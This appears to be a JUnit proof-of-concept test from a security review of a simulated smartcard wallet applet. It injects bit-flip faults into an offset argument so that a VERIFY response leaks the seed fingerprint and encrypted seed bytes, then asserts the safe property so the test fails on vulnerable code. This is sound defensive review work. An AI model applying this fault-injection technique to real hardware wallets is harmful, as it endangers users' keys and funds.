// SPDX-FileCopyrightText: 2026 QuantX
// SPDX-License-Identifier: AGPL-3.0-or-later
package org.qntx.card.review6;

import static org.junit.jupiter.api.Assertions.assertEquals;

import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Map;
import org.junit.jupiter.api.Test;
import org.qntx.card.host.Bip32;
import org.qntx.card.host.Ids;
import org.qntx.card.host.Session;
import org.qntx.card.review5.Poc5;
import org.qntx.card.sim.Card;
import org.qntx.card.sim.Fault;
import org.qntx.card.tests.Spec;
import org.qntx.card.tests.Vecs;

/**
 * Review6 PoC of finding F1: {@code Wallet.walletInfo} passes its constant {@code Seal.OFF_MEMBERS
 * = 2} as the {@code off} argument of {@code Seal.read}, which has no per-field bounds. A single
 * bit flip of that argument (2 XOR 0x20 = 34, 2 XOR 0x40 = 66 — the §9.2 fault model allows any bit
 * flip of a data value or API offset) makes the verified {@code VERIFY} response carry seal bytes
 * from beyond the members block, including windows of the seed fingerprint {@code fp =
 * SHA-256("qntx-card/v1/fingerprint" ‖ seed)} (§10.1), which threat model P1/C1 lists as never
 * output. The JUnit assertions assert the SAFE property, so the test FAILS on current main — that
 * failure is the demonstration.
 */
final class WalletInfoFingerprintTest {

    @Test
    void sealReadOffsetFlipReleasesTheFingerprint() throws Exception {
        java.util.List<String> outputs = new java.util.ArrayList<>();
        java.util.List<Map<String, String>> runs = new java.util.ArrayList<>();
        for (String semantics : new String[] {"copy", "read"}) {
            Poc5.ChildOut r = Poc5.child(WalletInfoFingerprintTest.class, ";ext", semantics);
            Poc5.saveEvidence(getClass().getSimpleName() + "-" + semantics, r.out());
            assertEquals(0, r.exit(), r.out());
            outputs.add(r.out());
            runs.add(r.values());
        }
        for (int i = 0; i < runs.size(); i++) {
            Map<String, String> v = runs.get(i);
            String out = outputs.get(i);
            // CONTROL must pass: the unfaulted VERIFY response is the honest WalletInfo
            assertEquals("9000", v.get("CONTROL_SW"), out);
            assertEquals("true", v.get("CONTROL_EQ_EXPECTED"), out);
            assertEquals("false", v.get("CONTROL_FP_WINDOW"), out);
        }
        for (int i = 0; i < runs.size(); i++) {
            Map<String, String> v = runs.get(i);
            String out = outputs.get(i);
            // the safe property of P1/C1: no 16-byte window of fp in any VERIFY response
            // with SW 9000 — each of these FAILS on current main, which is the PoC
            assertEquals("false", v.get("CASE_A_FP_WINDOW_IN_RESPONSE"), out);
            assertEquals("false", v.get("CASE_B_FP_WINDOW_IN_RESPONSE"), out);
            assertEquals("false", v.get("CASE_C_FP_WINDOW_IN_RESPONSE"), out);
        }
    }

    private static final byte[] FP_LABEL = ascii("qntx-card/v1/fingerprint");

    private static byte[] ascii(String s) {
        byte[] out = new byte[s.length()];
        for (int i = 0; i < s.length(); i++) out[i] = (byte) s.charAt(i);
        return out;
    }

    private static String hex(byte[] b) {
        if (b == null) return "null";
        StringBuilder sb = new StringBuilder(2 * b.length);
        for (byte x : b) sb.append(String.format("%02x", x & 0xFF));
        return sb.toString();
    }

    private static byte[] sha256(byte[]... parts) {
        try {
            MessageDigest d = MessageDigest.getInstance("SHA-256");
            for (byte[] p : parts) d.update(p);
            return d.digest();
        } catch (java.security.GeneralSecurityException e) {
            throw new IllegalStateException(e);
        }
    }

    private static byte[] sha512(byte[] part) {
        try {
            return MessageDigest.getInstance("SHA-512").digest(part);
        } catch (java.security.GeneralSecurityException e) {
            throw new IllegalStateException(e);
        }
    }

    private static byte[] cat(byte[]... parts) {
        int n = 0;
        for (byte[] p : parts) n += p.length;
        byte[] out = new byte[n];
        int o = 0;
        for (byte[] p : parts) {
            System.arraycopy(p, 0, out, o, p.length);
            o += p.length;
        }
        return out;
    }

    /** fp = SHA-256("qntx-card/v1/fingerprint" ‖ seed) — §10.1, independent host oracle. */
    private static byte[] fingerprint(byte[] seed) {
        return sha256(FP_LABEL, seed);
    }

    /** True when some contiguous {@code width}-byte window of {@code fp} appears in {@code out}. */
    private static boolean containsWindow(byte[] out, byte[] fp, int width) {
        if (out == null) return false;
        for (int f = 0; f + width <= fp.length; f++) {
            for (int r = 0; r + width <= out.length; r++) {
                boolean eq = true;
                for (int i = 0; i < width; i++) eq &= fp[f + i] == out[r + i];
                if (eq) return true;
            }
        }
        return false;
    }

    /**
     * The first offset in {@code out} at which {@code width} contiguous bytes of {@code fp} sit.
     */
    private static int windowOffset(byte[] out, byte[] fp, int width) {
        if (out == null) return -1;
        for (int r = 0; r + width <= out.length; r++) {
            for (int f = 0; f + width <= fp.length; f++) {
                boolean eq = true;
                for (int i = 0; i < width; i++) eq &= fp[f + i] == out[r + i];
                if (eq) return r;
            }
        }
        return -1;
    }

    /** The first other member ID: 15 zero bytes ‖ 0x03, so seal[34] = 0x03 for the off'=34 case. */
    private static byte[] id2() {
        byte[] id = new byte[16];
        id[15] = 0x03;
        return id;
    }

    private static byte[] id3() {
        return Arrays.copyOf(sha256(ascii("review6 F1 ID3")), 16);
    }

    /** CREATE P1=1 data: accessHash(32) ‖ seed(64) ‖ others — §9.4. */
    private static byte[] createImported(byte[] accessHash, byte[] seed, byte[]... others) {
        byte[][] parts = new byte[2 + others.length][];
        parts[0] = accessHash;
        parts[1] = seed;
        System.arraycopy(others, 0, parts, 2, others.length);
        return cat(parts);
    }

    private static String sw(org.qntx.card.host.Response r) {
        return String.format("%04x", r.sw());
    }

    /** The reflection oracle of case B: the card's persistent seal bytes, fp at [51, 83). */
    private static byte[] sealBytes(Card card) {
        Object applet = card.applet(Spec.WALLET_AID);
        Object wallet = Poc5.field(applet, "wallet");
        Object seal = Poc5.field(wallet, "seal");
        return (byte[]) Poc5.field(seal, "seal");
    }

    /** The session seed VERIFY decrypted into transient memory, read by reflection. */
    private static byte[] memSeed(Card card) {
        Object applet = card.applet(Spec.WALLET_AID);
        Object mem = Poc5.field(applet, "mem");
        return (byte[]) Poc5.field(mem, "seed");
    }

    public static void main(String[] args) {
        try {
            run();
        } catch (Throwable t) {
            System.out.println("FATAL=" + t);
            t.printStackTrace(System.out);
            System.exit(1);
        }
    }

    private static void run() throws Exception {
        Poc5.Site site =
                Poc5.argSite(
                        "org.qntx.card.Wallet", "walletInfo", "org/qntx/card/Seal", "read", 1, 0);
        System.out.println("SITE_WEAVING=" + org.qntx.card.sim.Agent.siteWeaving());
        System.out.println("ARG_SITE=" + site.key());
        System.out.println("ARG_TARGET=" + site.target());
        System.out.println(
                "BITFLIP_NOTE=off 34 = 2 XOR 0x20 (single-bit flip, bit 5); off 66 = 2 XOR 0x40"
                        + " (single-bit flip, bit 6); Fault.SITE_FLIP only flips bit 0 (value ^ 1),"
                        + " reaching off 3 — modelled as case D");
        System.out.println(
                "OCCURRENCE_NOTE=armed with nth=1 immediately before the measured VERIFY of a"
                        + " fresh OPEN, after CREATE; the site exists only in Wallet.walletInfo, so"
                        + " the first execution after arming is that VERIFY's WalletInfo read —"
                        + " confirmed by the fp window landing in the response");

        byte[] accessHash = Vecs.accessHash();
        byte[] seedA = sha512(ascii("review6 F1 A"));
        byte[] fpA = fingerprint(seedA);
        System.out.println("SEED_A=" + hex(seedA));
        System.out.println("FP_A=" + hex(fpA));

        // CONTROL: unfaulted CREATE + fresh OPEN + VERIFY — the honest WalletInfo
        {
            Card card = Vecs.factory();
            byte[] a = Vecs.cardA(card);
            card = Vecs.blankFor(card, a);
            Session session = Vecs.open(card);
            org.qntx.card.host.Response created =
                    Vecs.roundtrip(
                            card,
                            session,
                            0x21,
                            1,
                            0,
                            createImported(accessHash, seedA, id2(), id3()));
            System.out.println("CONTROL_CREATE_SW=" + sw(created));
            session = Vecs.open(card);
            org.qntx.card.host.Response verify =
                    Vecs.roundtrip(card, session, 0x22, 0, 0, accessHash);
            byte[] expected =
                    cat(
                            Bip32.masterPublicKey(seedA),
                            new byte[] {0x02, 0x03},
                            Ids.cardId(a),
                            id2(),
                            id3());
            System.out.println("CONTROL_SW=" + sw(verify));
            System.out.println("CONTROL_RESPONSE=" + hex(verify.data()));
            System.out.println("CONTROL_EXPECTED=" + hex(expected));
            System.out.println(
                    "CONTROL_EQ_EXPECTED="
                            + (verify.data() != null && Arrays.equals(verify.data(), expected)));
            System.out.println("CONTROL_FP_WINDOW=" + containsWindow(verify.data(), fpA, 16));
        }

        // CASE A: CREATE P1=1, host-sent SEED_A, others ID2 (ends 0x03) ‖ ID3; arm off' = 34.
        // p[0] = seal[34] = 0x03 passes the count check; the IDs field is then
        // seal[35..83) = ID3(16) ‖ fp(32) — the whole seed fingerprint.
        {
            Card card = Vecs.blankSelf();
            Session session = Vecs.open(card);
            org.qntx.card.host.Response created =
                    Vecs.roundtrip(
                            card,
                            session,
                            0x21,
                            1,
                            0,
                            createImported(accessHash, seedA, id2(), id3()));
            System.out.println("CASE_A_CREATE_SW=" + sw(created));
            session = Vecs.open(card);
            Fault.reset();
            Fault.armSite(site.key(), 1, Fault.SITE_FORCED, (short) 34);
            org.qntx.card.host.Response verify =
                    Vecs.roundtrip(card, session, 0x22, 0, 0, accessHash);
            Fault.reset();
            byte[] expectIds = cat(id3(), fpA);
            boolean idsMatch =
                    verify.data() != null
                            && verify.data().length == 83
                            && Arrays.equals(Arrays.copyOfRange(verify.data(), 35, 83), expectIds);
            System.out.println("CASE_A_SW=" + sw(verify));
            System.out.println("CASE_A_RESPONSE=" + hex(verify.data()));
            System.out.println("CASE_A_FP=" + hex(fpA));
            System.out.println("CASE_A_EXPECTED_IDS_FIELD=" + hex(expectIds));
            System.out.println("CASE_A_IDS_EQ_ID3_FP=" + idsMatch);
            System.out.println(
                    "CASE_A_FP_WINDOW_IN_RESPONSE=" + containsWindow(verify.data(), fpA, 16));
            System.out.println(
                    "CASE_A_FP_OFFSET_IN_RESPONSE=" + windowOffset(verify.data(), fpA, 16));
        }

        // CASE B: same arming but CREATE P1=0 — the seed is card-generated, unknown to the
        // host; the oracle is the card's own persistent seal bytes read by reflection after
        // the run ("card-state oracle"), cross-checked against SHA-256(label ‖ mem.seed)
        // with the transient session seed also read by reflection.
        {
            Card card = Vecs.blankSelf();
            Session session = Vecs.open(card);
            byte[] createData =
                    cat(accessHash, Vecs.entropy(), id2(), id3()); // P1=0: hash ‖ entropy ‖ others
            org.qntx.card.host.Response created =
                    Vecs.roundtrip(card, session, 0x21, 0, 0, createData);
            System.out.println("CASE_B_CREATE_SW=" + sw(created));
            session = Vecs.open(card);
            Fault.reset();
            Fault.armSite(site.key(), 1, Fault.SITE_FORCED, (short) 34);
            org.qntx.card.host.Response verify =
                    Vecs.roundtrip(card, session, 0x22, 0, 0, accessHash);
            Fault.reset();
            byte[] seal = sealBytes(card);
            byte[] fpCard = Arrays.copyOfRange(seal, 51, 83);
            byte[] seedCard = memSeed(card);
            byte[] fpRecomputed = fingerprint(seedCard);
            System.out.println("CASE_B_ORACLE=card-state oracle (reflection on the Seal object)");
            System.out.println("CASE_B_SW=" + sw(verify));
            System.out.println("CASE_B_RESPONSE=" + hex(verify.data()));
            System.out.println("CASE_B_SEAL_HEX=" + hex(seal));
            System.out.println("CASE_B_FP_CARD=" + hex(fpCard));
            System.out.println("CASE_B_SESSION_SEED=" + hex(seedCard));
            System.out.println(
                    "CASE_B_FP_EQ_SHA256_LABEL_SEED=" + Arrays.equals(fpCard, fpRecomputed));
            System.out.println(
                    "CASE_B_FP_WINDOW_IN_RESPONSE=" + containsWindow(verify.data(), fpCard, 16));
            System.out.println(
                    "CASE_B_FP_OFFSET_IN_RESPONSE=" + windowOffset(verify.data(), fpCard, 16));
        }

        // CASE C: single-member wallet, seed chosen so fp[15] ∈ {1, 2, 3}; arm off' = 66.
        // p[0] = seal[66] = fp[15] passes the count check; the IDs field is
        // seal[67..67+16c) = fp[16..32) (‖ ct bytes for c ≥ 2).
        {
            byte[] seedC = null;
            byte[] fpC = null;
            int index = -1;
            for (int i = 0; i < 1000; i++) {
                byte[] candidate = sha512(ascii("review6 F1 C " + i));
                byte[] fp = fingerprint(candidate);
                int c = fp[15] & 0xFF;
                if (c >= 1 && c <= 3) {
                    seedC = candidate;
                    fpC = fp;
                    index = i;
                    break;
                }
            }
            if (seedC == null) throw new IllegalStateException("no seed with fp[15] in [1,3]");
            int cCount = fpC[15] & 0xFF;
            Card card = Vecs.blankSelf();
            Session session = Vecs.open(card);
            org.qntx.card.host.Response created =
                    Vecs.roundtrip(card, session, 0x21, 1, 0, createImported(accessHash, seedC));
            System.out.println("CASE_C_CREATE_SW=" + sw(created));
            session = Vecs.open(card);
            Fault.reset();
            Fault.armSite(site.key(), 1, Fault.SITE_FORCED, (short) 66);
            org.qntx.card.host.Response verify =
                    Vecs.roundtrip(card, session, 0x22, 0, 0, accessHash);
            Fault.reset();
            byte[] expectFpWindow = Arrays.copyOfRange(fpC, 16, 32);
            boolean fpWindowPresent =
                    verify.data() != null
                            && verify.data().length >= 35 + 16
                            && Arrays.equals(
                                    Arrays.copyOfRange(verify.data(), 35, 35 + 16), expectFpWindow);
            boolean ctPresent =
                    cCount >= 2
                            && verify.data() != null
                            && verify.data().length == 35 + 16 * cCount;
            System.out.println("CASE_C_SEED_INDEX=" + index);
            System.out.println("CASE_C_FP15=" + cCount);
            System.out.println("CASE_C_SEED=" + hex(seedC));
            System.out.println("CASE_C_FP=" + hex(fpC));
            System.out.println("CASE_C_SW=" + sw(verify));
            System.out.println("CASE_C_RESPONSE=" + hex(verify.data()));
            System.out.println("CASE_C_EXPECTED_FP16_32=" + hex(expectFpWindow));
            System.out.println("CASE_C_FP16_32_AT_IDS_START=" + fpWindowPresent);
            System.out.println(
                    "CASE_C_FP_WINDOW_IN_RESPONSE=" + containsWindow(verify.data(), fpC, 16));
            System.out.println(
                    "CASE_C_FP_OFFSET_IN_RESPONSE=" + windowOffset(verify.data(), fpC, 16));
            System.out.println(
                    "CASE_C_CT_BYTES_NOTE=response ids field beyond the first 16 bytes is ct"
                            + " (the encrypted seed) for c >= 2; c="
                            + cCount);
            System.out.println("CASE_C_CT_BYTES_IN_RESPONSE=" + (cCount >= 2 && ctPresent));
        }

        // CASE D: Fault.SITE_FLIP — bit 0 only, off' = 2 ^ 1 = 3; p[0] = seal[3] = ID(A)[0],
        // the outcome depends on the card's random identity. This is what the repository
        // sweep's FLIP mode can reach.
        {
            Card card = Vecs.blankSelf();
            Session session = Vecs.open(card);
            org.qntx.card.host.Response created =
                    Vecs.roundtrip(
                            card,
                            session,
                            0x21,
                            1,
                            0,
                            createImported(accessHash, seedA, id2(), id3()));
            System.out.println("CASE_D_CREATE_SW=" + sw(created));
            session = Vecs.open(card);
            Fault.reset();
            Fault.armSite(site.key(), 1, Fault.SITE_FLIP);
            org.qntx.card.host.Response verify = null;
            String outcome;
            try {
                verify = Vecs.roundtrip(card, session, 0x22, 0, 0, accessHash);
                outcome =
                        "off 3: c = seal[3] = ID(A)[0]; if in [1,3] the response carries"
                                + " member-ID bytes only (not secret); SW "
                                + sw(verify);
            } catch (Exception e) {
                outcome = "off 3: the session broke before a response: " + e;
            }
            Fault.reset();
            System.out.println("CASE_D_SW=" + (verify == null ? "none" : sw(verify)));
            System.out.println("CASE_D_RESPONSE=" + (verify == null ? "none" : hex(verify.data())));
            System.out.println("CASE_D_OUTCOME=" + outcome);
            System.out.println(
                    "CASE_D_FP_WINDOW_IN_RESPONSE="
                            + (verify != null && containsWindow(verify.data(), fpA, 16)));
        }
    }
}
